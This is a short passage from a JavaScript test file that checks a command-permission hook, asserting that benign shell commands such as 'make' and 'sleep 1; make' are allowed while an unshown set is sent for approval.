      const { permission } = await call(host, command, { sessionID: "cp10r27" });
      assert.equal(permission.effect, "ask", command);
    }
    for (const command of ["bash -c 'sleep 30; make'", "make", "sleep 1; make"]) {
      const { permission } = await call(host, command, { sessionID: "cp10r27" });
      assert.equal(permission.effect, "allow", `${command}: ${permission.message}`);
    }
  });
});
